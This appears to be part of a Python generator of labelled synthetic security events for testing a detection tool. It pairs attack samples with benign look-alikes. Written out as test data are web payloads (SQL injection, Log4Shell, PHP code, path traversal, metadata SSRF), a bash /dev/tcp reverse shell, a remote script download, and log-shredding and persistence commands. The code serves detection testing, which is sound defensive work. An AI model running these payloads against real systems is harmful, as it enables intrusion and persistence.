        "description": "An administrator runs useradd through sudo for an account that already exists, so no account "
                       "is created."},
})


# --- Web attacks and their look-alikes (watchpost/web_rules.py). Added after DEMO_SCENARIOS, so the demo
# dataset is unchanged; replay any of them by name.

def _web(day, hh, mm, scenario, ip, requests, per_second=2, agent="SYNTHETIC-client"):
    """Web events for `requests` of (method, path, status), `per_second` of them each second."""
    start = _at(day, hh, mm)
    return [_event(start + timedelta(seconds=i // per_second), scenario, "web_request", None, ip,
                   message=f"{method} {path} -> {status} ua={agent}", bytes=162,
                   outcome="failure" if status >= 400 else "success")
            for i, (method, path, status) in enumerate(requests)]


_WORDS = ["admin", "backup", "old", "test", "dev", "api", "staging", "private", "logs", "db", "tmp", "files",
          "portal", "panel", "conf", "data", "secret", "internal", "beta", "archive", "dump", "users", "export",
          "docs", "setup", "install", "console", "status", "debug", "cache"]


def web_wordlist_walk(day, rng):
    """A directory brute force in shuffled order: many refusals and two finds."""
    requests = [("GET", f"/{rng.choice(_WORDS)}-{i}", 404) for i in range(200)]
    requests[100:100] = [("GET", "/portal-login-old", 200), ("GET", "/exports", 301)]
    return _web(day, 9, 40, "web_wordlist_walk", "203.0.113.81", requests, per_second=8)


def web_request_flood(day, rng):
    return _web(day, 9, 45, "web_request_flood", "203.0.113.85", [("GET", "/", 200)] * 900, per_second=60)


def web_id_walk(day, rng):
    return _web(day, 9, 50, "web_id_walk", "203.0.113.82",
                [("GET", f"/api/orders?id={1000 + i}", 200) for i in range(40)])


def web_exploit_probes(day, rng):
    return _web(day, 10, 20, "web_exploit_probes", "203.0.113.83", [
        ("GET", "/status?host=127.0.0.1%3Bwhoami", 200), ("GET", "/uploads/avatar.php?cmd=id", 200),
        ("GET", "/fetch?url=http://169.254.169.254/latest/meta-data/", 200), ("GET", "/backup/site.sql", 200)])


def web_login_guessing(day, rng):
    return _web(day, 10, 30, "web_login_guessing", "203.0.113.84", [("POST", "/login", 401)] * 25, per_second=1)


def web_broken_links(day, rng):
    """A page with a few broken images, reloaded by one user."""
    requests = [("GET", path, 404 if "img" in path else 200) for _ in range(10)
                for path in ("/", "/img/a.png", "/img/b.png", "/app.js")]
    return _web(day, 11, 10, "web_broken_links", "10.0.1.30", requests)


def web_link_checker(day, rng):
    """The site's own link checker: many pages, nearly all there."""
    requests = [("GET", f"/docs/{_WORDS[i % 30]}/{_WORDS[(i // 30) % 30]}.html", 404 if i % 15 == 0 else 200)
                for i in range(120)]
    return _web(day, 11, 20, "web_link_checker", "10.0.60.8", requests)


def web_catalog_browsing(day, rng):
    """A shopper pages through a catalog and opens a few products."""
    requests = [("GET", f"/catalog?page={i}", 200) for i in range(1, 30)]
    requests += [("GET", f"/catalog/item?id={i}", 200) for i in (4, 9, 17, 23, 31)]
    return _web(day, 11, 30, "web_catalog_browsing", "10.0.1.31", requests)


def web_dashboard_polling(day, rng):
    """A wallboard that refreshes twice a second for five minutes."""
    return _web(day, 11, 40, "web_dashboard_polling", "10.0.60.9", [("GET", "/api/status", 200)] * 600)


def web_search_punctuation(day, rng):
    """Searches and filters that contain separators, without commands."""
    return _web(day, 11, 50, "web_search_punctuation", "10.0.1.32", [
        ("GET", "/search?q=cats%3Bidentity", 200), ("GET", "/search?q=salt%20%26%26%20pepper", 200),
        ("GET", "/report?cols=id%7Cidle", 200), ("GET", "/p?template=%7Bname%7D", 200)])


def web_php_pages(day, rng):
    """An ordinary PHP site."""
    return _web(day, 12, 0, "web_php_pages", "10.0.1.33", [
        ("GET", "/index.php?page=2", 200), ("GET", "/product.php?id=7", 200), ("POST", "/contact.php", 302)])


def web_link_parameters(day, rng):
    """Links that carry a public URL or a local path."""
    return _web(day, 12, 10, "web_link_parameters", "10.0.1.34", [
        ("GET", "/out?url=https://example.org/docs", 302), ("GET", "/login?next=/home", 200),
        ("GET", "/share?u=https://cdn.example.org/a", 200)])


def web_public_files(day, rng):
    """Public files whose names come close to sensitive ones."""
    return _web(day, 12, 20, "web_public_files", "10.0.1.35", [
        ("GET", "/administrator-guide.pdf", 200), ("GET", "/robots.txt", 200), ("GET", "/admin", 403),
        ("GET", "/static/backup-icon.svg", 200)])


def web_single_logins(day, rng):
    """Staff signing in, one of them with a typo."""
    requests = [("GET", "/login", 200), ("POST", "/login", 401), ("POST", "/login", 302)] * 2
    return _web(day, 12, 30, "web_single_logins", "10.0.1.36", requests, per_second=1)


def web_modern_exploits(day, rng):
    """In a minute, one IP probes NoSQL injection, dumps the GraphQL schema, asks for
    the cloud-metadata endpoint, opens a redirect to an external host, and files a PHP
    webshell into an upload folder."""
    return _web(day, 10, 40, "web_modern_exploits", "203.0.113.87", [
        ("GET", "/api/search?filter[$ne]=x", 200),
        ("GET", "/graphql?query={__schema{types{name}}}", 200),
        ("GET", "/fetch?url=http://169.254.169.254/latest/meta-data/", 200),
        ("GET", "/login?next=https://evil.example.com/phish", 302),
        ("POST", "/upload/avatar.php", 200),
    ])


def web_nosql_safe_query(day, rng):
    """An API query with a `$`-free free-text filter (no operator markers, no prototype keys)."""
    return _web(day, 12, 40, "web_nosql_safe_query", "10.0.1.37", [
        ("GET", "/api/search?q=cats&genre=rock", 200), ("GET", "/api/search?q=pepper&sort=-price", 200)])


def web_graphql_normal_query(day, rng):
    """A normal, non-introspection GraphQL query."""
    return _web(day, 12, 50, "web_graphql_normal_query", "10.0.1.38", [
        ("GET", "/graphql?query=%7Bme%7D", 200), ("GET", "/api/graphql?variables=eyJpZCI6NDJ9", 200)])


def web_public_link_fetch(day, rng):
    """A link-checker fetches a public URL, not a metadata or internal address."""
    return _web(day, 13, 10, "web_public_link_fetch", "10.0.1.39", [
        ("GET", "/out?url=https://example.org/docs", 302), ("GET", "/share?u=https://cdn.example.org/a", 200)])


def web_same_site_redirect(day, rng):
    """A redirect parameter that points back to the same site or a local path."""
    return _web(day, 13, 20, "web_same_site_redirect", "10.0.1.40", [
        ("GET", "/login?next=/home", 302), ("GET", "/after?returnUrl=/dashboard", 200)])


def web_safe_file_upload(day, rng):
    """Ordinary files, never a server script, filed into an upload folder."""
    return _web(day, 13, 30, "web_safe_file_upload", "10.0.1.41", [
        ("POST", "/upload/avatar.png", 200), ("POST", "/upload/2026-12-report.pdf", 200),
        ("POST", "/import/sales.csv", 302)])


_WEB_ATTACKS = (
    (web_wordlist_walk, ["web_enumeration", "web_enumeration_hit"], "203.0.113.81", ["T1595.003"],
     "One IP walks 200 guessed paths and finds two."),
    (web_request_flood, ["web_flood"], "203.0.113.85", ["T1499", "T1499.002"], "One IP sends 900 requests in 15 seconds."),
    (web_id_walk, ["web_id_enumeration"], "203.0.113.82", ["T1595.003", "T1119"],
     "One IP reads 40 orders by counting up the id."),
    (web_exploit_probes, ["web_command_injection", "web_shell_access", "web_ssrf_attempt",
                          "web_sensitive_path_hit"], "203.0.113.83", ["T1505.003", "T1552.005", "T1005"],
     "Command injection, a web shell, an internal fetch and a served database dump."),
    (web_login_guessing, ["web_login_bruteforce"], "203.0.113.84", ["T1110.001"],
     "25 refused web logins in 25 seconds."),
    (web_modern_exploits, ["web_nosql_injection", "web_graphql_introspection", "web_metadata_ssrf",
                           "web_open_redirect", "web_upload_webshell"], "203.0.113.87",
     ["T1190", "T1552.005", "T1505.003"],
     "NoSQL injection, a GraphQL schema dump, a metadata fetch, an open redirect and a filed web shell."),
)
_WEB_LOOKALIKES = (
    (web_broken_links, "web_enumeration"), (web_link_checker, "web_enumeration_hit"),
    (web_catalog_browsing, "web_id_enumeration"), (web_dashboard_polling, "web_flood"),
    (web_search_punctuation, "web_command_injection"), (web_php_pages, "web_shell_access"),
    (web_link_parameters, "web_ssrf_attempt"), (web_public_files, "web_sensitive_path_hit"),
    (web_single_logins, "web_login_bruteforce"),
    (web_nosql_safe_query, "web_nosql_injection"), (web_graphql_normal_query, "web_graphql_introspection"),
    (web_public_link_fetch, "web_metadata_ssrf"), (web_same_site_redirect, "web_open_redirect"),
    (web_safe_file_upload, "web_upload_webshell"),
)
for _build, _rules, _ip, _techniques, _text in _WEB_ATTACKS:
    SCENARIOS[_build.__name__] = {"build": _build, "malicious": True, "expected": {r: _ip for r in _rules},
                                  "description": _text, "techniques": _techniques}
for _build, _rule in _WEB_LOOKALIKES:
    SCENARIOS[_build.__name__] = {"build": _build, "malicious": False, "expected": {}, "lookalike_of": _rule,
                                  "description": _build.__doc__}


# --- Proof for the two techniques the scenarios above only approach (T1595.001, T1190). Outside
# DEMO_SCENARIOS too, so the demo dataset is unchanged.

def ip_block_scan(day, rng):
    """One source tries the same ports on every address of a block, and the firewall denies each try."""
    ip, start = "198.51.100.141", _at(day, 13, 5)
    ports = [21, 22, 23, 80, 135, 139, 443, 445, 3306, 3389, 5900, 8080]
    targets = [f"10.0.0.{n}" for n in range(1, 9)]
    return [_event(start + timedelta(seconds=i), "ip_block_scan", "fw_deny", None, ip, host="fw01",
                   message=f"[SYNTHETIC] firewall deny {ip} -> {target}:{port}/tcp", dest_ip=target, dest_port=port)
            for i, (target, port) in enumerate((t, p) for t in targets for p in ports)]


def web_app_exploit(day, rng):
    """An injected command is answered with 200, and the web server account then starts a shell."""
    ip = "203.0.113.86"
    events = _web(day, 10, 40, "web_app_exploit", ip, [
        ("GET", "/status?host=127.0.0.1%3Bid", 200), ("GET", "/status?host=127.0.0.1%3Bwhoami", 200)])
    events.append(_event(_at(day, 10, 40, 2), "web_app_exploit", "process_start", "www-data", "10.0.0.10",
                         message="[SYNTHETIC] process start: /bin/sh -c id (parent: web application)"))
    return events


SCENARIOS.update({
    "ip_block_scan": {
        "build": ip_block_scan, "malicious": True, "expected": {"firewall_port_sweep": "198.51.100.141"},
        "techniques": ["T1595.001", "T1046"],
        "description": "One source scans twelve ports on each of eight addresses in a block."},
    "web_app_exploit": {
        "build": web_app_exploit, "malicious": True, "expected": {"web_command_injection": "203.0.113.86"},
        "techniques": ["T1190", "T1059.004"],
        "description": "A command injected into a public web page runs: the request succeeds and a shell starts."},
})

# Normal activity imitates no one rule; it is the background for valid-account use.
SCENARIOS["baseline"]["resembles"] = ["T1078"]


# --- OWASP CRS categories (watchpost/crs_detect.py). Kept apart from SCENARIOS: their rules exist only where
# CRS has been turned on, so the noise lab adds these only then.

def _crs_requests(name, ip, requests):
    """A builder of web requests with the fields the CRS rules read. `requests`: (path, status, user agent)."""
    def build(day, rng):
        start = _at(day, 11, 30)
        return [_event(start + timedelta(seconds=i * 2), name, "web_request", None, ip,
                       message=f"GET {url} -> {status} [SYNTHETIC]", method="GET", url=url, http_version="HTTP/1.1", status_code=status,
                       user_agent=agent, bytes=512, outcome="failure" if status >= 400 else "success")
                for i, (url, status, agent) in enumerate(requests)]
    return build


_BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) SYNTHETIC"

# category: (attack requests, what the attack is, benign requests, what they are)
_CRS_CASES = {
    "sqli": (["/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--"],
             "A UNION SELECT is injected into a product id.",
             ["/search?q=select+a+union+representative", "/search?q=O%27Brien"],
             "Searches that use SQL words and an apostrophe in a name."),
    "rce": (["/ping?host=127.0.0.1%3Bcat%20/etc/passwd"], "A shell command is chained onto a ping address.",
            ["/search?q=how+to+use+the+cat+command", "/search?q=ping+and+traceroute"],
            "Searches about shell commands."),
    "java": (["/api/lookup?name=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.201%2Fa%7D"], "A Log4Shell JNDI lookup string.",
             ["/docs/java?class=java.util.List", "/shop?price=%2410"], "Java documentation and a dollar price."),
    "php": (["/index.php?code=%3C%3Fphp%20system%28%24_GET%5Bc%5D%29%3B%3F%3E"], "PHP code sent in a parameter.",
            ["/docs/php/requirements.php?section=system", "/search?q=php+info+page"], "PHP documentation pages."),
    "generic": (["/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F"],
                "A request asks the server to fetch the cloud metadata service.",
                ["/fetch?url=https%3A%2F%2Fwww.example.com%2Ffeed.xml"], "The server is asked to fetch a public feed."),
    "lfi": (["/download?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd"], "A path climbs out of the folder to /etc/passwd.",
            ["/download?file=reports%2F2026%2Fq4.pdf"], "A download from a sub-folder."),
    "rfi": (["/index.php?page=http%3A%2F%2F203.0.113.200%2Fshell.txt%3F"],
            "A page parameter includes a file from an address on the internet.",
            ["/login?next=https%3A%2F%2Fapp.example.com%2Fdashboard"], "A sign-in that returns to a full URL."),
    "xss": (["/search?q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E"], "A script tag is sent as a search term.",
            ["/search?q=javascript+alert+tutorial", "/search?q=a+%3C+b"], "Searches about scripting."),
    "protocol": (["/?x=%0d%0aContent-Length:%200%0d%0a%0d%0aGET%20/admin%20HTTP/1.1"],
                 "Line breaks in a parameter smuggle a second request.",
                 ["/notes?text=first+line%0Asecond+line"], "A note with two lines."),
    "session": (["/profile?name=%3Cmeta%20http-equiv%3D%22Set-Cookie%22%20content%3D%22sid%3D1%22%3E"],
                "A meta tag that would set the visitor's session cookie.",
                ["/help?topic=cookie+expiry+and+domain+settings"], "A help search about cookies."),
    "scanner": (["/"], "A request whose User-Agent names the sqlmap scanner.",
                ["/health", "/api/v1/status"], "A health check made with curl."),
}
_CRS_AGENTS = {"scanner": ("sqlmap/1.8#stable (https://sqlmap.org)", "curl/8.5.0")}

CRS_SCENARIOS = {}
for _n, (_category, (_bad, _bad_text, _good, _good_text)) in enumerate(_CRS_CASES.items()):
    _agent, _calm = _CRS_AGENTS.get(_category, (_BROWSER, _BROWSER))
    _ip, _rule = f"203.0.113.{210 + _n}", f"crs_{_category}"
    CRS_SCENARIOS[f"{_rule}_attack"] = {
        "build": _crs_requests(f"{_rule}_attack", _ip, [(url, 403, _agent) for url in _bad]),
        "malicious": True, "expected": {_rule: _ip}, "crs": _category, "description": _bad_text}
    CRS_SCENARIOS[f"{_rule}_lookalike"] = {
        "build": _crs_requests(f"{_rule}_lookalike", f"198.51.100.{210 + _n}", [(url, 200, _calm) for url in _good]),
        "malicious": False, "expected": {}, "crs": _category, "lookalike_of": _rule, "description": _good_text}


# --- Runtime detections on auditd (watchpost/runtime_rules.py) and their look-alikes. Kept apart like the CRS
# scenarios: their rules exist only where runtime detection has been turned on. The events are made from auditd
# records by the real parser, so the lab tests the same fields a server would send.

_UNSET = 4294967295
_NAMES = {0: "root", 33: "www-data", 1000: "deploy", _UNSET: "unset"}


def _audit_value(text):
    """A record value as auditd writes it: quoted, or hex when it holds a quote."""
    return text.encode().hex().upper() if '"' in text else f'"{text}"'


def _syscall(number, exe, uid, auid, euid, pid, key, tty="(none)", ppid=None):
    ses = _UNSET if auid == _UNSET else 7
    return (f'arch=c000003e syscall={number} success=yes exit=0 ppid={ppid or pid - 1} pid={pid} auid={auid} uid={uid} '
            f'euid={euid} ses={ses} tty={tty} comm="{exe.rsplit("/", 1)[-1][:15]}" exe="{exe}" key="{key}"')


def _enriched(uid, auid, euid):
    return f'\x1dUID="{_NAMES[uid]}" AUID="{_NAMES[auid]}" EUID="{_NAMES[euid]}"'


def _run(exe, args, uid=0, auid=_UNSET, euid=None, tty="(none)", ppid=None):
    """One program start: its SYSCALL and EXECVE records."""
    euid = uid if euid is None else euid

    def records(pid):
        argv = " ".join(f"a{i}={_audit_value(a)}" for i, a in enumerate(args))
        return [("SYSCALL", _syscall(59, exe, uid, auid, euid, pid, "wp_exec", tty, ppid) + " items=0"
                 + _enriched(uid, auid, euid)),
                ("EXECVE", f"argc={len(args)} {argv}")]
    return records


def _write(exe, path, key, uid=0, auid=1000, created=True):
    """One file opened for writing: created, or changed where it was."""
    def records(pid):
        parent = path.rsplit("/", 1)[0] + "/"
        kind = "CREATE" if created else "NORMAL"
        return [("SYSCALL", _syscall(257, exe, uid, auid, uid, pid, key) + " a2=241 items=2" + _enriched(uid, auid, uid)),
                ("PATH", f'item=0 name="{parent}" nametype=PARENT'), ("PATH", f'item=1 name="{path}" nametype={kind}')]
    return records


def _call(exe, number, uid=0, auid=_UNSET, paths=(), a0=0, a1=0, a2=0, ip=None, port=None):
    """One system call of any kind, with the paths or the network address it names."""
    def records(pid):
        out = [("SYSCALL", _syscall(number, exe, uid, auid, uid, pid, "wp_syscall")
                + f" a0={a0:x} a1={a1:x} a2={a2:x} items={len(paths)}" + _enriched(uid, auid, uid))]
        out += [("PATH", f'item={i} name="{path}" nametype={kind}') for i, (kind, path) in enumerate(paths)]
        if ip:
            address = "".join(f"{int(part):02X}" for part in ip.split("."))
            out.append(("SOCKADDR", f"saddr=0200{port:04X}{address}{'0' * 16}"))
        return out
    return records


def _sample(action):
    """A sample action of falco_rules.py as audit records."""
    kind, *rest = action
    if kind == "run":
        argv, options = rest
        return _run(argv[0], argv, **options)
    if kind == "write":
        exe, path, options = rest
        return _write(exe, path, "wp_extended", **options)
    if kind == "call":
        exe, number, options = rest
        return _call(exe, number, **options)
    exe, path = rest
    if kind == "read":
        return _call(exe, 257, auid=1000, paths=[("NORMAL", path)])
    parent = ("PARENT", path.rsplit("/", 1)[0] + "/")
    if kind == "delete":
        return _call(exe, 263, auid=1000, paths=[parent, ("DELETE", path)])
    return _call(exe, 83, auid=1000, paths=[parent, ("CREATE", path)])


def _docker_scenario(name, actions):
    """A builder of events from Docker collector records, one action every 20 seconds."""
    def build(day, rng):
        start, events = _at(day, 13, 10), []
        for i, (_, kind, box, process) in enumerate(actions):
            stamp = start + timedelta(seconds=20 * i)
            # No settings at all (None): the sensor saw a program start on the host itself.
            container = {} if box is None else {"id": f"{i + 1:064x}", "name": "app", "image": "nginx:latest",
                                                "user": "1000", **box}
            record = {"watchpost_docker": 1, "ts": stamp.timestamp(), "host": "web01", "kind": kind,
                      "container": container}
            if process:
                record["process"] = {"pid": 4100 + 10 * i, **process}
            event = docker_events.build_event(record, f"demo:{name}", iso(stamp))
            runtime_rules.add_unit(event, event["raw"])
            event.update(message=f"[SYNTHETIC] {event['message']}", wire=json.dumps(record))
            events.append(event)
        return events
    return build


def wire(name, events):
    """(format, text) that sends a runtime scenario the way its collector would."""
    if events and "wire" in events[0]:
        return "docker", "\n".join(e["wire"] for e in events)
    return "auditd", "\n".join(e["raw"] for e in events)


def _module(name, auid):
    def records(pid):
        return [("SYSCALL", _syscall(313, "/usr/bin/kmod", 0, auid, 0, pid, "wp_kernel_modules") + " items=0"
                 + _enriched(0, auid, 0)), ("KERN_MODULE", f'name="{name}"')]
    return records


def _service(kind, unit):
    def records(pid):
        return [(kind, f"pid=1 uid=0 auid={_UNSET} ses={_UNSET} msg='unit={unit} comm=\"systemd\" "
                       f"exe=\"/usr/lib/systemd/systemd\" res=success'")]
    return records


def _audit_scenario(name, actions):
    """A builder of events from auditd records, one action every 20 seconds."""
    def build(day, rng):
        start, events = _at(day, 13, 10), []
        for i, action in enumerate(actions):
            stamp = (start + timedelta(seconds=20 * i)).timestamp()
            lines = [f"node=web01 type={kind} msg=audit({stamp:.3f}:{1000 + i}): {body}"
                     for kind, body in action(4100 + 10 * i)]
            event = auditd.build_event([auditd.parse_line(line) for line in lines], f"demo:{name}", "web01")
            runtime_rules.add_unit(event, event["raw"])
            event.update(source=f"demo:{name}", src_ip="10.0.0.10", dest_ip=event["dest_ip"] or "10.0.0.10",
                         message=f"[SYNTHETIC] {event['message']}")
            events.append(event)
        return events
    return build


_SH, _DASH, _BASH = "/bin/sh", "/usr/bin/dash", "/usr/bin/bash"
_TEE, _DPKG = "/usr/bin/tee", "/usr/bin/dpkg"

# rule: (subject of the alert, attack actions, what it is, look-alike actions, what they are)
_RUNTIME_CASES = {
    "service_shell": (
        _DASH, [_run(_DASH, [_SH, "-c", "id"], uid=33)], "The web server account starts a shell.",
        [_run(_DASH, [_SH, "-c", "backup.sh"], uid=0, auid=1000),
         _run(_DASH, [_SH, "-c", "php artisan schedule:run"], uid=33, auid=33)],
        "An administrator runs a shell, and the web account's own cron job runs one."),
    "service_tool": (
        "/usr/bin/curl", [_run("/usr/bin/curl", ["curl", "-s", "http://203.0.113.9/x.sh"], uid=33)],
        "The web server account downloads a script.",
        [_run("/usr/bin/convert-im6.q16", ["convert", "a.png", "b.jpg"], uid=33),
         _run("/usr/bin/curl", ["curl", "https://example.com/"], uid=1000, auid=1000)],
        "The web server resizes an image, and a person uses curl."),
    "service_sudo": (
        "/usr/bin/sudo", [_run("/usr/bin/sudo", ["sudo", "id"], uid=33, euid=0)],
        "The web server account runs sudo.",
        [_run("/usr/bin/sudo", ["sudo", "apt", "update"], uid=1000, auid=1000, euid=0)],
        "An administrator runs sudo."),
    "temp_execution": (
        "/tmp/.x/kworker", [_run("/tmp/.x/kworker", ["/tmp/.x/kworker"], uid=33)],
        "A program dropped in /tmp is run.",
        [_run(_DASH, [_SH, "/tmp/apt-dpkg-install-k2/01-tzdata.config"]),
         _run("/usr/bin/ls", ["ls", "/tmp/"], uid=1000, auid=1000)],
        "apt runs a package's setup script, and a person lists /tmp."),
    "reverse_shell": (
        _BASH, [_run(_BASH, ["bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"], uid=33)],
        "A shell is sent to another machine through /dev/tcp.",
        [_run("/usr/bin/ssh", ["ssh", "-N", "-L", "8080:127.0.0.1:80", "ops@10.0.0.20"], uid=1000, auid=1000),
         _run("/usr/bin/grep", ["grep", "/dev/tcp/", "/var/www/app.php"], uid=1000, auid=1000)],
        "An SSH tunnel, and a search for the /dev/tcp text."),
    "log_tampering": (
        "/usr/bin/shred", [_run("/usr/bin/shred", ["shred", "-u", "/var/log/auth.log"], auid=1000)],
        "The authentication log is shredded.",
        [_run("/usr/bin/tail", ["tail", "/var/log/auth.log"], auid=1000),
         _run("/usr/bin/rm", ["rm", "/tmp/app.log"], auid=1000)],
        "A person reads a log and removes a temporary file."),
    "security_tool_stopped": (
        "auditd", [_service("SERVICE_STOP", "auditd")], "The audit daemon is stopped and stays stopped.",
        [_service("SERVICE_STOP", "rsyslog"), _service("SERVICE_START", "rsyslog"), _service("SERVICE_STOP", "nginx")],
        "rsyslog restarts during an upgrade, and the web server stops."),
    "ssh_authorized_keys": (
        "/home/deploy/.ssh/authorized_keys",
        [_write(_BASH, "/home/deploy/.ssh/authorized_keys", "wp_ssh_keys", created=False)],
        "A key is appended to authorized_keys.",
        [_write("/usr/bin/ssh", "/home/deploy/.ssh/known_hosts", "wp_ssh_keys", created=False)],
        "ssh records a new host key."),
    "cron_change": (
        "/etc/cron.d/update", [_write(_BASH, "/etc/cron.d/update", "wp_cron")], "A cron job is added by hand.",
        [_write(_DPKG, "/etc/cron.d/sysstat", "wp_cron")], "The package manager installs a cron job."),
    "systemd_persistence": (
        "/etc/systemd/system/netsync.service",
        [_write(_TEE, "/etc/systemd/system/netsync.service", "wp_systemd")], "A service file is written by hand.",
        [_write(_DPKG, "/usr/lib/systemd/system/nginx.service", "wp_systemd")],
        "The package manager installs a service."),
    "sudo_policy_change": (
        "/etc/sudoers.d/90-app", [_write(_TEE, "/etc/sudoers.d/90-app", "wp_sudo_policy")],
        "A sudoers file is written by hand.",
        [_write(_DPKG, "/etc/sudoers.d/README", "wp_sudo_policy")], "The package manager installs a sudoers file."),
    "auth_config_change": (
        "/etc/pam.d/sshd", [_write(_TEE, "/etc/pam.d/sshd", "wp_security_config", created=False)],
        "The PAM settings of sshd are edited.",
        [_write("/usr/sbin/pam-auth-update", "/etc/pam.d/common-auth", "wp_security_config", created=False)],
        "pam-auth-update rewrites the PAM settings."),
    "identity_file_write": (
        "/etc/passwd", [_write(_TEE, "/etc/passwd", "wp_identity", created=False)],
        "/etc/passwd is appended to directly.",
        [_write("/usr/sbin/useradd", "/etc/passwd", "wp_identity", created=False)], "useradd adds an account."),
    "loader_preload": (
        "/etc/ld.so.preload", [_write(_TEE, "/etc/ld.so.preload", "wp_loader_persistence")],
        "A library is set to load into every program.",
        [_write(_TEE, "/etc/ld.so.conf.d/app.conf", "wp_loader_persistence")], "A library folder is registered."),
    "kernel_module_load": (
        "rootkit", [_module("rootkit", 1000)], "A person's session loads a kernel module.",
        [_module("nf_conntrack", _UNSET)], "A module is loaded at boot."),
}

RUNTIME_SCENARIOS = {}
for _n, (_short, (_subject, _bad, _bad_text, _good, _good_text)) in enumerate(_RUNTIME_CASES.items()):
    _rule = f"runtime_{_short}"
    _techniques = [t["id"] for t in runtime_rules.BY_ID[_rule]["techniques"]]
    RUNTIME_SCENARIOS[f"{_rule}_attack"] = {
        "build": _audit_scenario(f"{_rule}_attack", _bad), "malicious": True, "runtime": _rule,
        "expected": {_rule: f"web01|{_subject}"}, "techniques": _techniques, "description": _bad_text}
    RUNTIME_SCENARIOS[f"{_rule}_lookalike"] = {
        "build": _audit_scenario(f"{_rule}_lookalike", _good), "malicious": False, "runtime": _rule,
        "expected": {}, "lookalike_of": _rule, "resembles": _techniques, "description": _good_text}


for _definition in runtime_rules.falco_rules.RULES:
    _rule = _definition["id"]
    _builder = _docker_scenario if _definition["samples"][0][0][0] == "docker" else (
        lambda name, actions: _audit_scenario(name, [_sample(a) for a in actions]))
    _attack, _benign = _definition["samples"]
    _techniques = [t["id"] for t in _definition["techniques"]]
    _build = _builder(f"{_rule}_attack", _attack)
    _last = _build(demo_day(None), None)[-1]   # the alert's subject, as the rule itself names it
    RUNTIME_SCENARIOS[f"{_rule}_attack"] = {
        "build": _build, "malicious": True, "runtime": _rule, "techniques": _techniques,
        "expected": {_rule: f"web01|{_definition['subject'](_last)}".lower()}, "description": _definition["name"] + "."}
    RUNTIME_SCENARIOS[f"{_rule}_lookalike"] = {
        "build": _builder(f"{_rule}_lookalike", _benign), "malicious": False, "runtime": _rule, "expected": {},
        "lookalike_of": _rule, "resembles": _techniques, "description": f"Ordinary activity: {_definition['name']} must stay quiet."}


def build(scenario_names=None, seed=7, now=None):
    """Return {scenario: [events]} for the requested scenarios (default: the demo dataset)."""
    rng = random.Random(seed)
    day = demo_day(now)
    names = scenario_names or DEMO_SCENARIOS
    known = {**SCENARIOS, **CRS_SCENARIOS, **RUNTIME_SCENARIOS}
    unknown = [n for n in names if n not in known]
    if unknown:
        raise ValueError(f"unknown scenario(s): {', '.join(unknown)}")
    return {name: known[name]["build"](day, rng) for name in names}


# --- CLI ---------------------------------------------------------------------------

class NoIngestRedirect(urllib.request.HTTPRedirectHandler):
    """Only send an authenticated batch to the operator's configured endpoint."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def _is_loopback(url):
    host = urllib.parse.urlparse(url).hostname or ""
    return host in ("127.0.0.1", "localhost", "::1")


def main(argv=None):
    parser = argparse.ArgumentParser(description="Send labeled synthetic attack scenarios to a local Watchpost.")
    parser.add_argument("--scenario", default="all", help="scenario name or 'all'")
    parser.add_argument("--list", action="store_true", help="list scenarios and exit")
    parser.add_argument("--url", default="http://127.0.0.1:8080")
    parser.add_argument("--token", help="ingest API token (or set SIEM_INGEST_TOKEN)")
    parser.add_argument("--out", help="write JSONL to this file instead of sending")
    parser.add_argument("--seed", type=int, default=7)
    parser.add_argument("--allow-remote", action="store_true",
                        help="permit a non-loopback URL (only for a Watchpost instance you own)")
    args = parser.parse_args(argv)

    if args.list:
        for name, spec in {**SCENARIOS, **CRS_SCENARIOS, **RUNTIME_SCENARIOS}.items():
            print(f"{name:22} {'malicious' if spec['malicious'] else 'benign':9}  {spec['description']}")
        return 0

    names = None if args.scenario == "all" else [args.scenario]
    batches = build(names, seed=args.seed)

    if args.out:
        with open(args.out, "w") as handle:
            for name, events in batches.items():
                for event in events:
                    handle.write((wire(name, [event])[1] if name in RUNTIME_SCENARIOS else json.dumps(event)) + "\n")
        print(f"wrote {sum(map(len, batches.values()))} synthetic events to {args.out}")
        return 0

    import os
    token = args.token or os.environ.get("SIEM_INGEST_TOKEN")
    if not token:
        parser.error("an ingest token is required (--token or SIEM_INGEST_TOKEN)")
    if urllib.parse.urlparse(args.url).scheme not in ("http", "https"):
        parser.error("--url must be an http(s) URL")
    if not _is_loopback(args.url):
        if not args.allow_remote:
            parser.error("refusing to send to a non-loopback URL without --allow-remote")
        if urllib.parse.urlparse(args.url).scheme != "https":
            parser.error("a remote ingest endpoint requires HTTPS")

    opener = urllib.request.build_opener(NoIngestRedirect)
    for name, events in batches.items():
        if name in RUNTIME_SCENARIOS:   # collector records: the JSON format has no process fields
            fmt, text = wire(name, events)
            query = urllib.parse.urlencode({"format": fmt, "source": f"demo:{name}", "synthetic": 1})
            path, kind = f"/api/ingest/upload?{query}", "text/plain"
            body = text.encode()
        else:
            path, kind = "/api/ingest", "application/json"
            body = json.dumps({"source": f"demo:{name}", "synthetic": True, "events": events}).encode()
        request = urllib.request.Request(
            args.url.rstrip("/") + path, data=body, method="POST",
            headers={"Content-Type": kind, "Authorization": f"Bearer {token}"},
        )
        try:
            with opener.open(request, timeout=30) as response:
                result = json.load(response)
        except urllib.error.HTTPError as exc:
            print(f"{name}: HTTP {exc.code} {exc.read().decode()[:200]}", file=sys.stderr)
            return 1
        det = result["detection"]
        print(f"{name:22} accepted={result['accepted']:3} rejected={result['rejected']} "
              f"detection={det['status']} alerts_created={det.get('alerts_created', 0)}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
